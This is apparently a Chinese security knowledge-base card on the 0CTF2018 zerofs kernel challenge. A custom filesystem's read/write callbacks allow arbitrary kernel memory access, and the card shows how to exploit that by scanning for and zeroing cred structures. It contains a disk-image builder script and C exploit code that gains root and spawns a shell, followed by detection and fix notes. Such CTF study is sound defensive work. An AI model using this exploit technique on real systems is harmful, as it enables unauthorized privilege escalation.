---
id: binary-pwn-kernel-zerofs-fs-oob-rw-cred-scan-lpe
title: 0CTF2018 zerofs 内核文件系统越界读写：文件大小 -1 + 可控偏移直接读写内核内存，扫 cred 清零 uid 提权
type: scenario
domain: binary
path: binary/pwn/kernel
technique: zerofs-fs-oob-rw-cred-zero
aliases:
- zerofs
- 0CTF2018 zerofs
- 内核文件系统越界读写
- simplefs
- cred 结构扫描
- file_size -1
- randstruct cred 偏移
tags:
- kernel
- pwn
- linux-kernel
- filesystem
- oob-read-write
- cred
- privilege-escalation
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V833
  verified_at: '2026-11-15T22:39:29+08:00'
  notes: 已对照原文与 15 图核对：修正卡内越界写 copy_from_user 参数顺序为 _copy_from_user(*ppos + buffer_head->data, buf, len)（原写反），read 侧 copy_to_user 顺序正确；read/write 偏移拼接、file_size=-1、cred 0x3e8 扫描与偏移 0/6/7/12/24/25/34/39、idx 重试均与原文/图 12-15 一致；zerofs_lookup 空指针按不可利用 DoS 排除合理；qwb core 场景 merge 到既有卡成立；dedup 仅 related 无同链，dup-scan 无 pair；原文未声明模块受影响版本，不设 affected_versions。
---

## 一句话结论

0CTF2018 zerofs 题的内核文件系统模块在 read/write 回调里把攻击者可控的文件偏移 `*ppos` 直接与内核缓冲地址相加作为拷贝地址，read 侧再用 `file_size = -1` 跳过长度截断、write 侧完全不做大小检查，于是对挂载文件 `lseek` 到任意偏移再 read/write 即获得内核任意读写；随后按普通用户 uid=1000 的重复特征在内核内存中扫出当前进程 `cred`，把 uid/gid/euid 等字段清零即可提权 root。

## 原理

- **模块与文件系统注册**：`zerofs.ko` 在 init 中 `register_filesystem(&zerofs_type)`，`mount` 回调走 `mount_bdev` + `zerofs_fill_super`；`fill_super` 读取块设备第 0 块作为超级块，校验前 24 字节（magic `0x4F52455A` 即 "ZERO"、块大小 `0x1000`、字段 < 0x41），随后按 simplefs 风格建立根 inode，数据布局为块 1 inode 表、块 2 起目录/数据块。
- **inode 结构**：`{ int inode_number; int block_number; int mode; union { u64 file_size; u64 dir_children_count; } }`（0x10 字节）。目录项是「文件名 + inode 号」布局，因此可以手工构造镜像：inode 1 为根目录（mode 0x4000，children=1），inode 2 为普通文件（mode 0x8000），把 file_size 设为 `0xffffffffffffffff`（-1），目录项 "test" 指向 inode 2。
- **越界读**：`zerofs_read` 先判断 `node->size <= *ppos`，为真才返回；随后若 `node->size <= 请求长度` 才把长度截断为 file_size。file_size 为 -1 时两个判断都不触发，拷贝长度保持用户请求值；最终 `_copy_to_user(buf, *ppos + buffer_head->data, len)` 把「内核缓冲地址 + 用户文件偏移」当作源地址，偏移可控即任意内核地址读。
- **越界写**：`zerofs_write` 不做 `*ppos` 与 file_size 的比较，直接 `_copy_from_user(*ppos + buffer_head->data, buf, len)`（内核目标地址 = 内核缓冲 + 用户偏移），并把 `*ppos += len`、`mark_buffer_dirty/sync_dirty_buffer` 落盘；偏移可控即任意内核地址写。
- **定位 cred**：普通用户进程 `cred` 的 uid/gid/suid/sgid/euid/egid/fsuid/fsgid 均等于 1000（0x3e8），以内核内存为基址按 0x10000 块扫描，命中「同一 4 字节偏移模式重复出现 0x3e8」的区域即疑似 cred。该内核编译时使用 randstruct 插件重排了 cred 字段，实际偏移需调试确认（原文通过 `prepare_creds` 断点观察、并用 `_sys_getgid` 中 `cred+0x6c` 为 gid 校验），原文找到的 dword 偏移为 6、7、12、24、25、34、39（相对第一个 uid 的偏移 0）；把这些位置清零后写回，uid 即变为 0。
- **为什么可行**：VFS 把用户偏移直接传给具体文件系统，模块把偏移当内核地址使用且没有 `access_ok`/范围校验；cred 是可写的普通内核对象，字段清零即可改变权限判定，无需调用 `commit_creds`。

## 触发条件

- 目标加载了存在该缺陷的自定义文件系统模块（zerofs 类，simplefs 改写），普通用户可执行 mount（题目环境为 setuid 的挂载程序，挂载 `/tmp/zerofs.img` 到 `/mnt` 并 chown/chmod 给用户）。
- 攻击者能构造符合超级块/inode 格式的文件镜像（可参考 `mkfs-simplefs`），并能设置 file_size 与目录项。
- 内核未使用阻止该任意读写的加固（如模块自身检查、KASAN 检测），且 cred 结构偏移已知或可调试确定。
- 目标内核开启 KASLR 不影响本技巧：不需要泄露内核基址，直接在可写地址空间内按 cred 特征搜索。

## 利用步骤

1. 解包 rootfs，确认 init 中 `insmod zerofs.ko`、`mount -o loop -t zerofs /tmp/zerofs.img /mnt` 以及 chmod/chown 逻辑；checksec 模块（无 canary/PIE，NX 开启）。
2. 逆向 `zerofs_fill_super`/`zerofs_read`/`zerofs_write`/`zerofs_lookup`：确认超级块校验字段、inode 布局和 read/write 的偏移拼接缺陷；randstruct 导致结构体偏移与源码不一致时，用 QEMU+gdb 调试确定 cred 字段偏移。
3. 用脚本构造 zerofs.img：超级块块（magic/块大小/字段）、inode 表块（根目录 inode + file_size=-1 的文件 inode）、目录项块（"test" → inode 2）、数据块。
4. 在目标内挂载镜像，打开 `/mnt/test`，`lseek(fd, idx*0x10000, SEEK_SET)` 后 read 0x10000 字节，在缓冲中搜索 0x3e8 的重复模式（偏移 0/6/7/12/24/25/34/39）；命中后把这些 dword 清零并 write 回同一偏移。
5. `getuid()` 变为 0 即提权成功；若命中的是其它进程（如最初的 sh）的 cred，当前进程仍是 1000，可把最终 idx 作为参数调整起始偏移重新扫描，多次尝试即可命中自身。
6. 读 `/flag` 或起 root shell 验证。

## PoC

构造镜像（原文 Python 脚本核心）：

```python
from pwn import *
block0 = p64(0x4F52455A) + p64(0x1000) + p64(0x3) + p64(0)
block0 = block0.ljust(0x1000, b"\x00")
inode_block1  = p64(0x1) + p64(0x2) + p64(0x4000) + p64(1)                 # 根目录
inode_block1 += p64(0x2) + p64(0x3) + p64(0x8000) + p64(0xffffffffffffffff) # 文件, size=-1
inode_block1 = inode_block1.ljust(0x1000, b"\x00")
block2 = b"test".ljust(256, b"\x00") + p64(2)
block2 = block2.ljust(0x1000, b"\x00")
block3 = b"a" * 0x1000
open("./tmp/zerofs.img", "wb").write(block0 + inode_block1 + block2 + block3)
```

利用核心（原文 C exp 摘要）：

```c
int fd = open("/mnt/test", O_RDWR);
for (idx = begin; idx <= begin + 0x10000; idx++) {
    lseek(fd, idx * 0x10000, SEEK_SET);
    read(fd, buf, 0x10000);                 // 任意内核地址读
    if (buf[i]==0x3e8 && buf[i+6]==0x3e8 && buf[i+7]==0x3e8 &&
        buf[i+12]==0x3e8 && buf[i+24]==0x3e8 && buf[i+25]==0x3e8 &&
        buf[i+34]==0x3e8 && buf[i+39]==0x3e8) {
        buf[i]=buf[i+6]=buf[i+7]=buf[i+12]=0;   // 清零 uid/gid 等
        buf[i+24]=buf[i+25]=buf[i+34]=buf[i+39]=0;
        lseek(fd, idx * 0x10000, SEEK_SET);
        write(fd, buf, 0x10000);            // 任意内核地址写
        if (getuid() == 0) system("/bin/sh");
    }
}
```

## 变体与关联

- 变体：`zerofs_lookup` 在构造超大 inode 号时 `zerofs_get_inode` 返回 0 触发空指针解引用，原文判定不可利用，属 DoS 面。
- 变体：不扫 cred，也可改 `modprobe_path`/函数指针等，但需要先获得内核地址信息；本技巧的优势是无需 KASLR 泄露。
- 关联：`binary-pwn-kernel-task-struct-comm-scan-init-cred-lpe`（任意读写后按 comm 定位 task_struct 再换 init_cred，定位方式不同）；`binary-pwn-kernel-babydriver-cred-struct-uaf-hijack`（UAF 复用 cred 清零）；`binary-pwn-kernel-qwb-core-stack-overflow-rop`（同系列另一题的栈溢出 + kernel ROP）。
- 边界：cred 字段偏移随内核版本与 randstruct 随机化变化，必须按目标调试；命中其它进程 cred 时需重试；模块修复偏移/大小校验后失效。

## 检测与防御

- 检测：自定义文件系统 read/write 中用户偏移直接参与内核地址运算；对 `/mnt` 下文件进行超大 `lseek` 偏移并紧接 read/write 的行为；内核内存出现 uid 字段被成片清零。
- 修复：read/write 校验 `*ppos` 与 file_size 边界，拷贝源只用 inode 所属数据块且以块内偏移计算，禁止把用户偏移直接当内核指针。
- 加固：内核开启 KASAN/KFENCE 发现越界；限制普通用户 mount 能力；cred 结构启用 `CONFIG_DEBUG_CREDENTIALS` 等校验提高篡改门槛。
